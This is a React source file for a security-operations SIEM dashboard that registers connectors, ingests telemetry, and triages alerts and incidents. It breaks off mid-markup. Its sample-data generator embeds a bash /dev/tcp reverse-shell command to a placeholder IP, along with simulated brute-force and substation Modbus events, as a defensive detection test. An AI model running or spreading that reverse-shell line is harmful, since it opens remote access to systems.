import React, { useCallback, useEffect, useMemo, useRef, useState } from 'react';
import {
  Activity,
  AlertOctagon,
  AlertTriangle,
  ArrowUpRight,
  CheckCircle2,
  Clock,
  Database,
  Filter,
  Flame,
  Inbox,
  Lock,
  PauseCircle,
  PlayCircle,
  Plus,
  Radio,
  RefreshCw,
  Search,
  Send,
  ShieldAlert,
  ShieldCheck,
  Target,
  FileCheck2,
  XCircle,
} from 'lucide-react';
import {
  createSovereignTenant,
  DEFAULT_PILOT_TENANT_ID,
  fetchVerifiedSession,
  listAccessibleTenants,
  resolveFirestoreTenantAdmin,
  TenantRecord,
  VerifiedSessionResponse,
} from '../../lib/foundationStore';
import {
  createSecurityIncident,
  fetchMitreCoverage,
  fetchSocAuditLogs,
  IngestCommitResult,
  ingestTelemetryBatch,
  listSecurityAlerts,
  listSecurityEvents,
  listSecurityIncidents,
  listTelemetryConnectors,
  MitreCoverageResponse,
  promoteAlertToIncident,
  registerTelemetryConnector,
  runAlertCorrelation,
  SecurityAlertRecord,
  SecurityEventRecord,
  SecurityIncidentRecord,
  SocAuditTrailResponse,
  TelemetryConnectorRecord,
  transitionSecurityAlert,
  updateConnectorStatus,
  updateSecurityIncident,
} from '../../lib/siemStore';
import {
  ALERT_STATUS_VALUES,
  AlertStatus,
  ALLOWED_ALERT_TRANSITIONS,
  ALLOWED_INCIDENT_TRANSITIONS,
  BASELINE_CORRELATION_RULES,
  CONNECTOR_AUTH_MODE_VALUES,
  CONNECTOR_RETRY_POLICY_VALUES,
  CONNECTOR_TYPE_LABELS,
  CONNECTOR_TYPE_VALUES,
  ConnectorAuthMode,
  ConnectorRetryPolicy,
  ConnectorType,
  INCIDENT_PRIORITY_VALUES,
  IncidentPriority,
  IncidentStatus,
  OCSF_CATEGORY_VALUES,
  OCSF_SCHEMA_VERSION,
  SIEM_PROVENANCE_VALUES,
  SIEM_SEVERITY_VALUES,
  SiemProvenance,
  SiemSeverity,
} from '../../shared/siemSchema';

import {
  LoadingSkeleton,
  ModalDialog,
  WorkflowGuidanceBanner,
} from '../ui/PlatformPrimitives';

export type SiemSubTab = 'connectors' | 'events' | 'alerts' | 'incidents' | 'mitre';

interface SocCoreSiemPanelProps {
  locale: 'bn' | 'en';
  initialSubTab?: SiemSubTab;
}

const SEVERITY_BADGE: Record<SiemSeverity, string> = {
  CRITICAL: 'bg-[var(--status-danger-bg)] text-[var(--status-danger)] border-[var(--status-danger-border)]',
  HIGH: 'bg-orange-500/15 text-orange-700 dark:text-orange-300 border-orange-500/40',
  MEDIUM: 'bg-[var(--status-warning-bg)] text-[var(--status-warning)] border-[var(--status-warning-border)]',
  LOW: 'bg-[var(--accent-subtle)] text-[var(--accent-primary)] border-[var(--status-info-border)]',
  INFO: 'bg-[var(--surface-secondary)] text-[var(--text-secondary)] border-[var(--border-strong)]',
};

const ALERT_STATUS_BADGE: Record<AlertStatus, string> = {
  OPEN: 'bg-[var(--status-danger-bg)] text-[var(--status-danger)] border-[var(--status-danger-border)]',
  TRIAGED: 'bg-[var(--status-warning-bg)] text-[var(--status-warning)] border-[var(--status-warning-border)]',
  IN_PROGRESS: 'bg-[var(--accent-subtle)] text-[var(--accent-primary)] border-[var(--status-info-border)]',
  ESCALATED: 'bg-purple-500/15 text-purple-700 dark:text-purple-300 border-purple-500/40',
  RESOLVED: 'bg-[var(--status-success-bg)] text-[var(--status-success)] border-[var(--status-success-border)]',
  FALSE_POSITIVE: 'bg-[var(--surface-secondary)] text-[var(--text-secondary)] border-[var(--border-strong)]',
  SUPPRESSED: 'bg-[var(--surface-secondary)] text-[var(--text-muted)] border-[var(--border-subtle)]',
};

const INCIDENT_STATUS_BADGE: Record<IncidentStatus, string> = {
  NEW: 'bg-[var(--status-danger-bg)] text-[var(--status-danger)] border-[var(--status-danger-border)]',
  TRIAGING: 'bg-[var(--status-warning-bg)] text-[var(--status-warning)] border-[var(--status-warning-border)]',
  CONTAINMENT: 'bg-orange-500/15 text-orange-700 dark:text-orange-300 border-orange-500/40',
  ERADICATION: 'bg-purple-500/15 text-purple-700 dark:text-purple-300 border-purple-500/40',
  RECOVERY: 'bg-[var(--accent-subtle)] text-[var(--accent-primary)] border-[var(--status-info-border)]',
  POST_INCIDENT_REVIEW: 'bg-indigo-500/15 text-indigo-700 dark:text-indigo-300 border-indigo-500/40',
  CLOSED: 'bg-[var(--status-success-bg)] text-[var(--status-success)] border-[var(--status-success-border)]',
};

function buildSampleCorrelationBurst(): string {
  const nowIso = new Date().toISOString();
  const nonce = Math.random().toString(16).slice(2, 8);
  return JSON.stringify(
    [
      {
        sourceEventId: `sim-auth-1-${nonce}`,
        occurredAt: nowIso,
        category: 'AUTHENTICATION',
        severity: 'MEDIUM',
        sourceHost: 'idp-edge-dhk-01',
        sourceIp: '198.51.100.42',
        targetAsset: 'portal-admin.gov.bd',
        actorLabel: 'admin-ops',
        action: 'ssh.login.failed',
        outcome: 'FAILURE',
        summary: 'Failed privileged SSH login attempt #1 from external IP',
      },
      {
        sourceEventId: `sim-auth-2-${nonce}`,
        occurredAt: nowIso,
        category: 'AUTHENTICATION',
        severity: 'MEDIUM',
        sourceHost: 'idp-edge-dhk-01',
        sourceIp: '198.51.100.42',
        targetAsset: 'portal-admin.gov.bd',
        actorLabel: 'admin-ops',
        action: 'ssh.login.failed',
        outcome: 'FAILURE',
        summary: 'Failed privileged SSH login attempt #2 from external IP',
      },
      {
        sourceEventId: `sim-auth-3-${nonce}`,
        occurredAt: nowIso,
        category: 'AUTHENTICATION',
        severity: 'HIGH',
        sourceHost: 'idp-edge-dhk-01',
        sourceIp: '198.51.100.42',
        targetAsset: 'portal-admin.gov.bd',
        actorLabel: 'admin-ops',
        action: 'ssh.login.failed',
        outcome: 'FAILURE',
        summary: 'Failed privileged SSH login attempt #3 triggering brute-force correlation threshold',
      },
      {
        sourceEventId: `sim-revshell-${nonce}`,
        occurredAt: nowIso,
        category: 'PROCESS_ACTIVITY',
        severity: 'CRITICAL',
        sourceHost: 'gw-cbs-prd-01',
        sourceIp: '10.240.12.8',
        targetAsset: 'gw-cbs-prd-01.bank.internal',
        actorLabel: 'www-data',
        action: 'process.exec',
        outcome: 'SUCCESS',
        summary: 'bash -i >& /dev/tcp/203.0.113.77/4444 0>&1 reverse shell spawned from web worker',
      },
      {
        malformedRecordWithoutSignal: true,
        note: 'Intentionally malformed event to verify Quarantine DLQ (zero silent drops)',
      },
    ],
    null,
    2,
  );
}

function buildSampleOtPassiveBurst(): string {
  const nowIso = new Date().toISOString();
  const nonce = Math.random().toString(16).slice(2, 8);
  return JSON.stringify(
    [
      {
        sourceEventId: `sim-ot-passive-${nonce}`,
        occurredAt: nowIso,
        category: 'OT_PASSIVE_TELEMETRY',
        severity: 'CRITICAL',
        sourceHost: 'ot-mirror-span-01',
        sourceIp: '10.88.4.19',
        targetAsset: 'pgcb-substation-plc-04',
        actorLabel: 'unregistered-engineering-ws',
        action: 'modbus.write_coil_observed',
        outcome: 'UNKNOWN',
        summary: 'Passive SPAN tap observed unexpected Modbus write_coil control frame toward substation breaker PLC',
      },
    ],
    null,
    2,
  );
}

export const SocCoreSiemPanel: React.FC<SocCoreSiemPanelProps> = ({
  locale,
  initialSubTab = 'connectors',
}) => {
  const bn = locale === 'bn';
  const [subTab, setSubTab] = useState<SiemSubTab>(initialSubTab);

  // Core session & tenant state
  const [loading, setLoading] = useState(true);
  const [busy, setBusy] = useState(false);
  const [errorMsg, setErrorMsg] = useState<string | null>(null);
  const [noticeMsg, setNoticeMsg] = useState<string | null>(null);

  const [session, setSession] = useState<VerifiedSessionResponse | null>(null);
  const [tenants, setTenants] = useState<TenantRecord[]>([]);
  const [activeTenantId, setActiveTenantId] = useState<string>(DEFAULT_PILOT_TENANT_ID);
  const activeTenantIdRef = useRef(activeTenantId);
  activeTenantIdRef.current = activeTenantId;

  // Persisted Phase 3 collections
  const [connectors, setConnectors] = useState<TelemetryConnectorRecord[]>([]);
  const [events, setEvents] = useState<SecurityEventRecord[]>([]);
  const [alerts, setAlerts] = useState<SecurityAlertRecord[]>([]);
  const [incidents, setIncidents] = useState<SecurityIncidentRecord[]>([]);
  const [mitreCoverage, setMitreCoverage] = useState<MitreCoverageResponse | null>(null);
  const [auditTrail, setAuditTrail] = useState<SocAuditTrailResponse | null>(null);

  // Connector registration form
  const [showConnForm, setShowConnForm] = useState(false);
  const [connName, setConnName] = useState('Dhaka-SOC-Linux-Audit-Forwarder-01');
  const [connType, setConnType] = useState<ConnectorType>('linux_audit');
  const [connAuthMode, setConnAuthMode] = useState<ConnectorAuthMode>('MTLS_CERT');
  const [connRetry, setConnRetry] = useState<ConnectorRetryPolicy>('EXPONENTIAL_BACKOFF');
  const [connRateLimit, setConnRateLimit] = useState(1000);
  const [connOtPassive, setConnOtPassive] = useState(false);
  const [connProvenance, setConnProvenance] = useState<SiemProvenance>('REAL');

  // Event Ingestion state
  const [selectedConnectorId, setSelectedConnectorId] = useState('');
  const [ingestProvenance, setIngestProvenance] = useState<SiemProvenance>('SIMULATED');
  const [rawJsonPayload, setRawJsonPayload] = useState(() => buildSampleCorrelationBurst());
  const [lastIngestResult, setLastIngestResult] = useState<IngestCommitResult | null>(null);

  // Event Explorer filters
  const [eventSearch, setEventSearch] = useState('');
  const [eventCategoryFilter, setEventCategoryFilter] = useState<string>('ALL');
  const [eventQuarantineFilter, setEventQuarantineFilter] = useState<'ALL' | 'ACCEPTED' | 'QUARANTINED'>('ALL');

  // Alert Workbench filters & selection
  const [alertStatusFilter, setAlertStatusFilter] = useState<string>('ALL');
  const [alertSeverityFilter, setAlertSeverityFilter] = useState<string>('ALL');
  const [selectedAlert, setSelectedAlert] = useState<SecurityAlertRecord | null>(null);
  const [alertNextStatus, setAlertNextStatus] = useState<AlertStatus>('TRIAGED');
  const [alertTriageNotes, setAlertTriageNotes] = useState('');
  const [promotePriority, setPromotePriority] = useState<IncidentPriority>('P1');

  // Incident Manager state
  const [showIncidentForm, setShowIncidentForm] = useState(false);
  const [incTitleEn, setIncTitleEn] = useState('');
  const [incTitleBn, setIncTitleBn] = useState('');
  const [incSeverity, setIncSeverity] = useState<SiemSeverity>('HIGH');
  const [incPriority, setIncPriority] = useState<IncidentPriority>('P2');
  const [incAssetsInput, setIncAssetsInput] = useState('');
  const [incEvidenceInput, setIncEvidenceInput] = useState('');
  const [incNotesInput, setIncNotesInput] = useState('');
  const [incProvenance, setIncProvenance] = useState<SiemProvenance>('REAL');

  const [selectedIncident, setSelectedIncident] = useState<SecurityIncidentRecord | null>(null);
  const [incEditStatus, setIncEditStatus] = useState<IncidentStatus>('TRIAGING');
  const [incEditPriority, setIncEditPriority] = useState<IncidentPriority>('P1');
  const [incEditNotes, setIncEditNotes] = useState('');
  const [incEditSummary, setIncEditSummary] = useState('');
  const [incEditNewEvidence, setIncEditNewEvidence] = useState('');

  const actorRole = useMemo(() => {
    if (!session) return 'SOC_ANALYST';
    return session.identity.isPlatformAdmin ? 'PLATFORM_SUPER_ADMIN' : (session.identity.roles[0] || 'SOC_ANALYST');
  }, [session]);

  const loadTenantSiemData = useCallback(async (tenantId: string) => {
    const [connList, evList, alList, incList, mitreRes, auditRes] = await Promise.all([
      listTelemetryConnectors(tenantId),
      listSecurityEvents(tenantId),
      listSecurityAlerts(tenantId),
      listSecurityIncidents(tenantId),
      fetchMitreCoverage(tenantId),
      fetchSocAuditLogs(tenantId),
    ]);
    setConnectors(connList);
    setEvents(evList);
    setAlerts(alList);
    setIncidents(incList);
    setMitreCoverage(mitreRes);
    setAuditTrail(auditRes);
    const firstActive = connList.find((c) => c.status === 'ACTIVE');
    if (firstActive) {
      setSelectedConnectorId((prev) =>
        connList.some((c) => c.id === prev && c.status === 'ACTIVE') ? prev : firstActive.id,
      );
    } else {
      setSelectedConnectorId('');
    }
  }, []);

  const refreshAll = useCallback(
    async (explicitTenantId?: string) => {
      setLoading(true);
      setErrorMsg(null);
      try {
        const verified = await fetchVerifiedSession();
        setSession(verified);

        let accessible = await listAccessibleTenants(verified.identity.isPlatformAdmin);
        if (accessible.length === 0 && verified.identity.isPlatformAdmin) {
          const fsAdmin = await resolveFirestoreTenantAdmin('');
          if (fsAdmin.isFirestorePlatformAdmin) {
            await createSovereignTenant({
              tenantId: DEFAULT_PILOT_TENANT_ID,
              slug: 'bd-sovereign-pilot',
              nameEn: 'Bangladesh Sovereign SOC Pilot Tenant',
              nameBn: 'বাংলাদেশ সার্বভৌম এসওসি পাইলট টেন্যান্ট',
              classificationBoundary: 'OFFICIAL',
              actorDisplayLabel: verified.identity.displayName || verified.identity.email,
            });
            accessible = await listAccessibleTenants(verified.identity.isPlatformAdmin);
          }
        }

        setTenants(accessible);
        const chosen =
          explicitTenantId ||
          (accessible.some((t) => t.tenantId === activeTenantIdRef.current)
            ? activeTenantIdRef.current
            : accessible[0]?.tenantId || DEFAULT_PILOT_TENANT_ID);

        setActiveTenantId(chosen);
        if (accessible.length > 0) {
          await loadTenantSiemData(chosen);
        }
      } catch (err: unknown) {
        setErrorMsg(err instanceof Error ? err.message : 'Failed to load Phase 3 SOC SIEM workspace.');
      } finally {
        setLoading(false);
      }
    },
    [loadTenantSiemData],
  );

  useEffect(() => {
    void refreshAll();
  }, [refreshAll]);

  // Derived KPIs
  const activeConnectorsCount = useMemo(
    () => connectors.filter((c) => c.status === 'ACTIVE').length,
    [connectors],
  );
  const quarantinedEventsCount = useMemo(
    () => events.filter((e) => e.quarantineStatus === 'QUARANTINED').length,
    [events],
  );
  const openAlertsCount = useMemo(
    () => alerts.filter((a) => !['RESOLVED', 'FALSE_POSITIVE', 'SUPPRESSED'].includes(a.status)).length,
    [alerts],
  );
  const activeIncidentsCount = useMemo(
    () => incidents.filter((i) => i.status !== 'CLOSED').length,
    [incidents],
  );

  // Filtered lists
  const filteredEvents = useMemo(() => {
    const q = eventSearch.trim().toLowerCase();
    return events.filter((ev) => {
      if (eventCategoryFilter !== 'ALL' && ev.category !== eventCategoryFilter) return false;
      if (eventQuarantineFilter !== 'ALL' && ev.quarantineStatus !== eventQuarantineFilter) return false;
      if (q) {
        const hay = `${ev.summary} ${ev.action} ${ev.targetAsset} ${ev.sourceHost} ${ev.actorLabel} ${ev.idempotencyKey} ${ev.mitreTechniques.join(' ')}`.toLowerCase();
        if (!hay.includes(q)) return false;
      }
      return true;
    });
  }, [events, eventSearch, eventCategoryFilter, eventQuarantineFilter]);

  const filteredAlerts = useMemo(() => {
    return alerts.filter((a) => {
      if (alertStatusFilter !== 'ALL' && a.status !== alertStatusFilter) return false;
      if (alertSeverityFilter !== 'ALL' && a.severity !== alertSeverityFilter) return false;
      return true;
    });
  }, [alerts, alertStatusFilter, alertSeverityFilter]);

  // Handlers
  const handleConnectorTypeChange = (nextType: ConnectorType) => {
    setConnType(nextType);
    if (nextType === 'ot_passive_tap') {
      setConnOtPassive(true);
      setConnAuthMode('PASSIVE_TAP');
    }
  };

  const handleRegisterConnector = async (e: React.FormEvent) => {
    e.preventDefault();
    setBusy(true);
    setErrorMsg(null);
    setNoticeMsg(null);
    try {
      const id = await registerTelemetryConnector({
        tenantId: activeTenantId,
        name: connName,
        connectorType: connType,
        authMode: connAuthMode,
        retryPolicy: connRetry,
        rateLimitPerMin: connRateLimit,
        otPassiveEnforced: connType === 'ot_passive_tap' ? true : connOtPassive,
        provenance: connProvenance,
        actorRole,
      });
      setNoticeMsg(
        bn
          ? `টেলিমেট্রি কানেক্টর নিবন্ধিত হয়েছে (${id}) এবং WORM অডিটে সংরক্ষিত হয়েছে।`
          : `Telemetry connector registered (${id}) and recorded in WORM audit ledger.`,
      );
      setShowConnForm(false);
      await loadTenantSiemData(activeTenantId);
      setSelectedConnectorId(id);
    } catch (err: unknown) {
      setErrorMsg(err instanceof Error ? err.message : 'Failed to register connector.');
    } finally {
      setBusy(false);
    }
  };

  const handleConnectorStatusChange = async (
    connector: TelemetryConnectorRecord,
    nextStatus: 'ACTIVE' | 'PAUSED' | 'REVOKED',
  ) => {
    setBusy(true);
    setErrorMsg(null);
    setNoticeMsg(null);
    try {
      await updateConnectorStatus({
        tenantId: activeTenantId,
        connector,
        nextStatus,
        actorRole,
      });
      setNoticeMsg(
        bn
          ? `কানেক্টর "${connector.name}" এর অবস্থা ${nextStatus} এ হালনাগাদ হয়েছে।`
          : `Connector "${connector.name}" updated to ${nextStatus}.`,
      );
      await loadTenantSiemData(activeTenantId);
    } catch (err: unknown) {
      setErrorMsg(err instanceof Error ? err.message : 'Failed to update connector status.');
    } finally {
      setBusy(false);
    }
  };

  const handleIngestBatch = async (e: React.FormEvent) => {
    e.preventDefault();
    setBusy(true);
    setErrorMsg(null);
    setNoticeMsg(null);
    try {
      const connector = connectors.find((c) => c.id === selectedConnectorId);
      if (!connector) {
        throw new Error(
          bn
            ? 'ইভেন্ট ইনজেস্ট করার আগে একটি ACTIVE কানেক্টর নিবন্ধন ও নির্বাচন করুন।'
            : 'Register and select an ACTIVE connector before ingesting telemetry events.',
        );
      }
      let parsedEvents: unknown;
      try {
        parsedEvents = JSON.parse(rawJsonPayload);
      } catch {
        throw new Error('Telemetry payload must be valid JSON (array of objects or single object).');
      }
      const eventArray = Array.isArray(parsedEvents) ? parsedEvents : [parsedEvents];
      if (eventArray.length === 0) {
        throw new Error('Provide at least one telemetry event in the JSON array.');
      }

      const result = await ingestTelemetryBatch({
        tenantId: activeTenantId,
        connector,
        provenance: ingestProvenance,
        rawEvents: eventArray,
        actorRole,
      });

      setLastIngestResult(result);
      setNoticeMsg(
        bn
          ? `ব্যাচ সম্পন্ন: ${result.persistedAccepted} গৃহীত, ${result.persistedQuarantined} কোয়ারেন্টাইন, ${result.skippedExistingDuplicates} ডুপ্লিকেট বাদ, ${result.persistedAlerts} নতুন অ্যালার্ট।`
          : `Batch committed: ${result.persistedAccepted} accepted, ${result.persistedQuarantined} quarantined, ${result.skippedExistingDuplicates} replay duplicates skipped, ${result.persistedAlerts} new alert(s).`,
      );
      await loadTenantSiemData(activeTenantId);
    } catch (err: unknown) {
      setErrorMsg(err instanceof Error ? err.message : 'Ingestion pipeline failed.');
    } finally {
      setBusy(false);
    }
  };

  const handleOpenAlertTriage = (alert: SecurityAlertRecord) => {
    setSelectedAlert(alert);
    const allowed = ALLOWED_ALERT_TRANSITIONS[alert.status];
    setAlertNextStatus(allowed[0] ?? alert.status);
    setAlertTriageNotes(alert.triageNotes || '');
    setPromotePriority(alert.severity === 'CRITICAL' ? 'P1' : 'P2');
  };

  const handleSubmitAlertTransition = async () => {
    if (!selectedAlert) return;
    setBusy(true);
    setErrorMsg(null);
    setNoticeMsg(null);
    try {
      await transitionSecurityAlert({
        tenantId: activeTenantId,
        alert: selectedAlert,
        nextStatus: alertNextStatus,
        triageNotes: alertTriageNotes,
        assignToSelf: true,
        actorRole,
      });
      setNoticeMsg(
        bn
          ? `অ্যালার্ট ${selectedAlert.ruleId} এখন ${alertNextStatus} অবস্থায় সংরক্ষিত হয়েছে।`
          : `Alert ${selectedAlert.ruleId} transitioned to ${alertNextStatus} and audited.`,
      );
      setSelectedAlert(null);
      await loadTenantSiemData(activeTenantId);
    } catch (err: unknown) {
      setErrorMsg(err instanceof Error ? err.message : 'Failed to update alert.');
    } finally {
      setBusy(false);
    }
  };

  const handlePromoteAlert = async () => {
    if (!selectedAlert) return;
    setBusy(true);
    setErrorMsg(null);
    setNoticeMsg(null);
    try {
      const incidentId = await promoteAlertToIncident({
        tenantId: activeTenantId,
        alert: selectedAlert,
        priority: promotePriority,
        analystNotes: alertTriageNotes,
        actorRole,
      });
      setNoticeMsg(
        bn
          ? `অ্যালার্টটি ${promotePriority} ইনসিডেন্ট (${incidentId}) এ উন্নীত হয়েছে।`
          : `Alert promoted to ${promotePriority} incident (${incidentId}) and recorded in server repository.`,
      );
      setSelectedAlert(null);
      await loadTenantSiemData(activeTenantId);
      setSubTab('incidents');
    } catch (err: unknown) {
      setErrorMsg(err instanceof Error ? err.message : 'Failed to promote alert to incident.');
    } finally {
      setBusy(false);
    }
  };

  const handleRunCrossBatchCorrelation = async () => {
    setBusy(true);
    setErrorMsg(null);
    setNoticeMsg(null);
    try {
      const res = await runAlertCorrelation({ tenantId: activeTenantId, windowHours: 24 });
      setNoticeMsg(
        bn
          ? `২৪-ঘণ্টার কোরিলেশন সম্পন্ন: ${res.evaluatedEventCount}টি ইভেন্ট যাচাই করে ${res.newAlertsCreated.length}টি নতুন অ্যালার্ট তৈরি হয়েছে।`
          : `24h correlation evaluated ${res.evaluatedEventCount} event(s) and created ${res.newAlertsCreated.length} new alert(s).`,
      );
      await loadTenantSiemData(activeTenantId);
    } catch (err: unknown) {
      setErrorMsg(err instanceof Error ? err.message : 'Correlation run failed.');
    } finally {
      setBusy(false);
    }
  };

  const handleCreateIncident = async (e: React.FormEvent) => {
    e.preventDefault();
    setBusy(true);
    setErrorMsg(null);
    setNoticeMsg(null);
    try {
      const id = await createSecurityIncident({
        tenantId: activeTenantId,
        titleEn: incTitleEn,
        titleBn: incTitleBn || incTitleEn,
        severity: incSeverity,
        priority: incPriority,
        relatedAssets: incAssetsInput.split(',').map((s) => s.trim()).filter(Boolean),
        evidenceRefs: incEvidenceInput.split(',').map((s) => s.trim()).filter(Boolean),
        analystNotes: incNotesInput,
        provenance: incProvenance,
        actorRole,
      });
      setNoticeMsg(
        bn
          ? `নতুন ইনসিডেন্ট (${id}) তৈরি ও অডিট হয়েছে।`
          : `Security incident (${id}) created and logged in WORM audit chain.`,
      );
      setShowIncidentForm(false);
      setIncTitleEn('');
      setIncTitleBn('');
      setIncAssetsInput('');
      setIncEvidenceInput('');
      setIncNotesInput('');
      await loadTenantSiemData(activeTenantId);
    } catch (err: unknown) {
      setErrorMsg(err instanceof Error ? err.message : 'Failed to create incident.');
    } finally {
      setBusy(false);
    }
  };

  const handleOpenIncidentEditor = (inc: SecurityIncidentRecord) => {
    setSelectedIncident(inc);
    const allowed = ALLOWED_INCIDENT_TRANSITIONS[inc.status];
    setIncEditStatus(allowed[0] ?? inc.status);
    setIncEditPriority(inc.priority);
    setIncEditNotes(inc.analystNotes);
    setIncEditSummary(inc.postIncidentSummary);
    setIncEditNewEvidence('');
  };

  const handleUpdateIncident = async () => {
    if (!selectedIncident) return;
    setBusy(true);
    setErrorMsg(null);
    setNoticeMsg(null);
    try {
      await updateSecurityIncident({
        tenantId: activeTenantId,
        incident: selectedIncident,
        nextStatus: incEditStatus,
        priority: incEditPriority,
        analystNotes: incEditNotes,
        postIncidentSummary: incEditSummary,
        newEvidenceRef: incEditNewEvidence,
        actorRole,
      });
      setNoticeMsg(
        bn
          ? `ইনসিডেন্ট ${selectedIncident.id} এর অবস্থা ${incEditStatus} এ হালনাগাদ হয়েছে।`
          : `Incident ${selectedIncident.id} updated to ${incEditStatus} and audited.`,
      );
      setSelectedIncident(null);
      await loadTenantSiemData(activeTenantId);
    } catch (err: unknown) {
      setErrorMsg(err instanceof Error ? err.message : 'Failed to update incident.');
    } finally {
      setBusy(false);
    }
  };

  const isIngestionGap = (conn: TelemetryConnectorRecord): boolean => {
    if (conn.status !== 'ACTIVE') return false;
    if (conn.lastIngestedAtMs === 0) return true;
    return Date.now() - conn.lastIngestedAtMs > 24 * 60 * 60 * 1000;
  };

  if (loading) {
    return (
      <div className="space-y-3" aria-busy="true">
        <div className="flex items-center gap-2 text-xs text-[var(--text-secondary)]">
          <RefreshCw className="h-3.5 w-3.5 animate-spin text-[var(--accent-primary)]" />
          <span>
            {bn
              ? 'ফেজ ৩ SOC কোর ও OCSF-1.1 SIEM ওয়ার্কস্পেস লোড হচ্ছে...'
              : 'Loading Phase 3 SOC Core & OCSF-1.1 SIEM workspace...'}
          </span>
        </div>
        <LoadingSkeleton rows={5} />
      </div>
    );
  }

  return (
    <div className="space-y-5">
      <WorkflowGuidanceBanner
        title={
          bn
            ? 'SOC SIEM পাইপলাইন: কানেক্টর → OCSF ইনজেশন → অ্যালার্ট ট্রায়াজ → ইনসিডেন্ট → MITRE অডিট'
            : 'SOC SIEM Pipeline: Connectors → OCSF-1.1 Ingestion → Alert Triage → Incidents → MITRE & WORM Audit'
        }
        description={
          bn
            ? 'সক্রিয় কানেক্টর নিবন্ধন করে টেলিমেট্রি ব্যাচ ইনজেস্ট করুন; প্রতিটি ইভেন্ট DLQ যাচাই, OCSF-1.1 নরমালাইজেশন এবং SHA-256 অডিট চেইনে সংরক্ষিত হয়।'
            : 'Register an ACTIVE connector, ingest JSON telemetry batches through Quarantine DLQ + OCSF-1.1 normalization, triage correlated alerts, and promote confirmed threats to tracked incidents.'
        }
        steps={
          bn
            ? ['কানেক্টর সক্রিয় করুন', 'OCSF ব্যাচ ইনজেস্ট', 'অ্যালার্ট ট্রায়াজ ও প্রমোট', 'ইনসিডেন্ট লাইফসাইকেল', 'MITRE ও WORM যাচাই']
            : ['Activate connector', 'Ingest OCSF-1.1 batch', 'Triage or promote alerts', 'Advance incident stage', 'Verify MITRE & WORM']
        }
      />

      {/* Header Banner */}
      <div className="rounded-lg border border-[var(--border-subtle)] bg-[var(--surface)] p-5 space-y-4">
        <div className="flex flex-col lg:flex-row lg:items-center justify-between gap-4">
          <div className="space-y-1">
            <div className="flex items-center gap-2 flex-wrap">
              <span className="rounded bg-[var(--status-success-bg)] border border-[var(--status-success-border)] px-2 py-0.5 text-[10px] font-mono font-semibold text-[var(--status-success)]">
                PHASE 3 · REAL PERSISTED
              </span>
              <span className="rounded bg-[var(--accent-subtle)] border border-[var(--status-info-border)] px-2 py-0.5 text-[10px] font-mono text-[var(--accent-primary)]">
                {OCSF_SCHEMA_VERSION.toUpperCase()}
              </span>
              <span className="rounded bg-[var(--surface-secondary)] border border-[var(--border-subtle)] px-2 py-0.5 text-[10px] font-mono text-[var(--text-secondary)]">
                13 CONNECTORS · 6 CORRELATION RULES
              </span>
            </div>
            <h2 className="text-lg font-bold text-[var(--text-primary)]">
              {bn
                ? 'জাতীয় SOC কোর, OCSF-1.1 ইভেন্ট পাইপলাইন, অ্যালার্ট ও ইনসিডেন্ট লাইফসাইকেল'
                : 'National SOC Core, OCSF-1.1 Event Pipeline, Alerts & Incident Lifecycle'}
            </h2>
            <p className="text-xs text-[var(--text-secondary)]">
              {bn
                ? 'প্রতিটি টেলিমেট্রি ব্যাচ সার্ভার-যাচাই, কোয়ারেন্টাইন DLQ, SHA-256 আইডেম্পোটেন্সি ডি-ডুপ্লিকেশন ও ডিটারমিনিস্টিক কোরিলেশনের মাধ্যমে Firestore ও WORM অডিট চেইনে সংরক্ষিত হয়।'
                : 'Every telemetry batch flows through server validation, Quarantine DLQ (zero silent drops), OCSF-1.1 normalization, SHA-256 idempotency deduplication, deterministic correlation, and WORM audit logging.'}
            </p>
          </div>

          <div className="flex items-center gap-2 flex-wrap">
            {tenants.length > 0 && (
              <select
                value={activeTenantId}
                onChange={(e) => {
                  const next = e.target.value;
                  setActiveTenantId(next);
                  void loadTenantSiemData(next);
                }}
                aria-label="Active Tenant"
                className="rounded-md border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-1.5 text-xs text-[var(--text-primary)] font-mono"
              >
                {tenants.map((t) => (
                  <option key={t.tenantId} value={t.tenantId}>
                    {bn ? t.nameBn : t.nameEn} ({t.tenantId})
                  </option>
                ))}
              </select>
            )}
            <button
              type="button"
              disabled={busy}
              onClick={() => void refreshAll(activeTenantId)}
              className="inline-flex items-center gap-1.5 rounded-md border border-[var(--border-strong)] bg-[var(--surface-secondary)] px-3 py-1.5 text-xs font-medium text-[var(--text-primary)] hover:border-[var(--accent-primary)] cursor-pointer disabled:opacity-50"
            >
              <RefreshCw className={`h-3.5 w-3.5 ${busy ? 'animate-spin' : ''}`} />
              {bn ? 'রিফ্রেশ' : 'Refresh'}
            </button>
          </div>
        </div>

        {/* KPI Strip */}
        <div className="grid grid-cols-2 lg:grid-cols-4 gap-3 pt-2 border-t border-[var(--border-subtle)]">
          <div className="rounded-md border border-[var(--border-subtle)] bg-[var(--surface-secondary)] p-3">
            <div className="text-[11px] text-[var(--text-muted)] font-mono">
              {bn ? 'সক্রিয় কানেক্টর' : 'ACTIVE CONNECTORS'}
            </div>
            <div className="mt-1 flex items-baseline gap-2">
              <span className="text-xl font-bold font-mono text-[var(--accent-primary)] tabular-nums">{activeConnectorsCount}</span>
              <span className="text-xs text-[var(--text-muted)]">/ {connectors.length}</span>
            </div>
          </div>
          <div className="rounded-md border border-[var(--border-subtle)] bg-[var(--surface-secondary)] p-3">
            <div className="text-[11px] text-[var(--text-muted)] font-mono">
              {bn ? 'OCSF-1.1 ইভেন্ট' : 'OCSF-1.1 EVENTS'}
            </div>
            <div className="mt-1 flex items-baseline gap-2">
              <span className="text-xl font-bold font-mono text-[var(--status-success)] tabular-nums">{events.length}</span>
              <span className="text-xs text-[var(--status-warning)] font-mono">
                ({quarantinedEventsCount} {bn ? 'কোয়ারেন্টাইন' : 'quarantined'})
              </span>
            </div>
          </div>
          <div className="rounded-md border border-[var(--border-subtle)] bg-[var(--surface-secondary)] p-3">
            <div className="text-[11px] text-[var(--text-muted)] font-mono">
              {bn ? 'চলমান অ্যালার্ট' : 'ACTIVE ALERTS'}
            </div>
            <div className="mt-1 flex items-baseline gap-2">
              <span className="text-xl font-bold font-mono text-[var(--status-danger)] tabular-nums">{openAlertsCount}</span>
              <span className="text-xs text-[var(--text-muted)]">/ {alerts.length} {bn ? 'মোট' : 'total'}</span>
            </div>
          </div>
          <div className="rounded-md border border-[var(--border-subtle)] bg-[var(--surface-secondary)] p-3">
            <div className="text-[11px] text-[var(--text-muted)] font-mono">
              {bn ? 'সক্রিয় ইনসিডেন্ট' : 'ACTIVE INCIDENTS'}
            </div>
            <div className="mt-1 flex items-baseline gap-2">
